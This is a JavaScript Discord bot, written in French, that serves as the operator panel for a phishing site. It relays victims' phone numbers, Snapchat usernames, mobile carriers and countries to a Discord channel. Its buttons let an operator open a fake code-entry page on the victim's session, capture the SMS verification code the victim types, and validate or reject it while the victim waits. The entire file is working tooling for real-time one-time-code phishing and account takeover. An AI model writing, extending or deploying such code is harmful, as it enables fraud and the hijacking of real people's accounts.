const { Client, GatewayIntentBits, EmbedBuilder, ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');

const client = new Client({ intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages] });

const CHANNEL_ID = process.env.CHANNEL_ID || '1579214760078086165';
const PORT = process.env.PORT || 3000;

// Communication directe avec server.js via require (même process)
// server.js exporte sendToBot et sessions
let serverModule = null;
function getServer() {
  if (!serverModule) serverModule = require('./server.js');
  return serverModule;
}

client.on('clientReady', () => {
  console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
  // S'enregistrer comme handler de messages du serveur
  getServer().setBotHandler(handleNewNumber, handleCodeEntered);
});

async function handleNewNumber(phoneNumber, meta) {
  console.log(`📱 Nouveau numéro: ${phoneNumber}`);
  try {
    const channel = await client.channels.fetch(CHANNEL_ID);
    const countryLabel = meta?.country === 'BE' ? 'Belgique' : meta?.country === 'CH' ? 'Suisse' : 'France';
    const extraLines = [
      meta?.username ? `👻 **Pseudo Snap** : \`${meta.username}\`` : null,
      meta?.platform ? `🛍 **Plateforme** : ${meta.platform}${meta.selection ? ` (${meta.selection})` : ``}` : null,
      meta?.operator ? `📡 **Opérateur** : ${meta.operator}` : null,
      `🌍 **Pays** : ${countryLabel}`
    ].filter(Boolean).join(`\n`);

    const embed = new EmbedBuilder()
      .setColor(0x8b5cf6)
      .setDescription(
        `📱 **NOUVEAU NUMERO**\n` +
        `\`\`\`\n${phoneNumber}\n\`\`\`\n` +
        `⏳ **EN ATTENTE DE CONFIRMATION**\n` +
        `Clique sur **Send Code** pour ouvrir la saisie du code ou sur **Faux Numéro** si le numéro est invalide.\n\n` +
        `${extraLines}\n` +
        `👑 **Modérateur** : ${client.user}\n` +
        `📅 **Date** : ${new Date().toLocaleDateString('fr-FR')}`
      );

    const row = new ActionRowBuilder().addComponents(
      new ButtonBuilder().setCustomId(`send_code_${phoneNumber}`).setLabel('Send Code').setStyle(ButtonStyle.Primary).setEmoji('📧'),
      new ButtonBuilder().setCustomId(`copy_number_${phoneNumber}`).setLabel('Copier le numéro').setStyle(ButtonStyle.Secondary).setEmoji('📋'),
      new ButtonBuilder().setCustomId(`invalid_number_${phoneNumber}`).setLabel('Faux Numéro').setStyle(ButtonStyle.Danger).setEmoji('🚫')
    );

    await channel.send({ embeds: [embed], components: [row] });
    console.log('✅ Message envoyé dans le salon');
  } catch (err) {
    console.error('❌ Erreur handleNewNumber:', err);
  }
}

async function handleCodeEntered(phoneNumber, code) {
  console.log(`🔐 Code saisi: ${code} pour ${phoneNumber}`);
  try {
    const channel = await client.channels.fetch(CHANNEL_ID);
    const embed = new EmbedBuilder()
      .setColor(0xf59e0b)
      .setDescription(
        `🔐 **CODE SAISI : \`${code}\`**\n\n` +
        `📱 **Numéro** : ${phoneNumber}\n\n` +
        `⏳ **L'utilisateur est sur la page d'attente...**\n` +
        `Valide ou rejette le code ci-dessous.`
      );

    const row = new ActionRowBuilder().addComponents(
      new ButtonBuilder().setCustomId(`valid_code_${phoneNumber}`).setLabel('Valider').setStyle(ButtonStyle.Success).setEmoji('✅'),
      new ButtonBuilder().setCustomId(`invalid_code_${phoneNumber}`).setLabel('Rejeter').setStyle(ButtonStyle.Danger).setEmoji('❌'),
      new ButtonBuilder().setCustomId(`invalid_number_${phoneNumber}`).setLabel('Faux Numéro').setStyle(ButtonStyle.Secondary).setEmoji('🚫')
    );

    await channel.send({ embeds: [embed], components: [row] });
  } catch (err) {
    console.error('❌ Erreur handleCodeEntered:', err);
  }
}

const ACTION_PREFIXES = ['send_code_', 'copy_number_', 'valid_code_', 'invalid_code_', 'invalid_number_'];

function parseButtonAction(customId) {
  const prefix = ACTION_PREFIXES.find(p => customId.startsWith(p));
  if (!prefix) return null;
  return { action: prefix.slice(0, -1), phoneNumber: customId.slice(prefix.length) };
}

const VERIFY_RESULTS = {
  valid_code:     { result: 'valid',          color: 0x22c55e, text: '✅ **Code VALIDÉ** — utilisateur redirigé vers la page de succès.' },
  invalid_code:   { result: 'invalid',        color: 0xef4444, text: '❌ **Code REJETÉ** — utilisateur invité à ressaisir.' },
  invalid_number: { result: 'invalid_number', color: 0xef4444, text: '🚫 **FAUX NUMÉRO** — utilisateur renvoyé au formulaire.' }
};

client.on('interactionCreate', async (interaction) => {
  if (!interaction.isButton()) return;
  const parsed = parseButtonAction(interaction.customId);
  if (!parsed) return;
  const { action, phoneNumber } = parsed;

  if (action === 'copy_number') {
    await interaction.reply({ content: `${phoneNumber}`, ephemeral: true });
    return;
  }

  if (action === 'send_code') {
    const ok = getServer().sendCodeToSession(phoneNumber);
    if (!ok) {
      await interaction.reply({ content: `⚠️ Session introuvable pour \`${phoneNumber}\` (l'utilisateur a peut-être fermé la page).`, ephemeral: true });
      return;
    }
    const embed = new EmbedBuilder().setColor(0x22c55e).setDescription(
      `✅ **Page de code ouverte pour \`${phoneNumber}\`**\n\n⏳ En attente du code...`
    );
    const row = new ActionRowBuilder().addComponents(
      new ButtonBuilder().setCustomId(`send_code_${phoneNumber}`).setLabel('Renvoyer').setStyle(ButtonStyle.Secondary).setEmoji('🔄'),
      new ButtonBuilder().setCustomId(`copy_number_${phoneNumber}`).setLabel('Copier le numéro').setStyle(ButtonStyle.Secondary).setEmoji('📋'),
      new ButtonBuilder().setCustomId(`invalid_number_${phoneNumber}`).setLabel('Faux Numéro').setStyle(ButtonStyle.Danger).setEmoji('🚫')
    );
    await interaction.update({ embeds: [embed], components: [row] });
    return;
  }

  const verifyConfig = VERIFY_RESULTS[action];
  if (!verifyConfig) return;

  const ok = getServer().sendResultToSession(phoneNumber, verifyConfig.result);
  if (!ok) {
    await interaction.reply({ content: `⚠️ Session introuvable pour \`${phoneNumber}\`.`, ephemeral: true });
    return;
  }
  await interaction.update({
    embeds: [new EmbedBuilder().setColor(verifyConfig.color).setDescription(verifyConfig.text)],
    components: []
  });
});

if (!process.env.DISCORD_TOKEN) {
  console.error('❌ DISCORD_TOKEN manquant');
  module.exports = {};
} else {
  client.login(process.env.DISCORD_TOKEN).catch(err => console.error('❌ Login bot:', err));
}
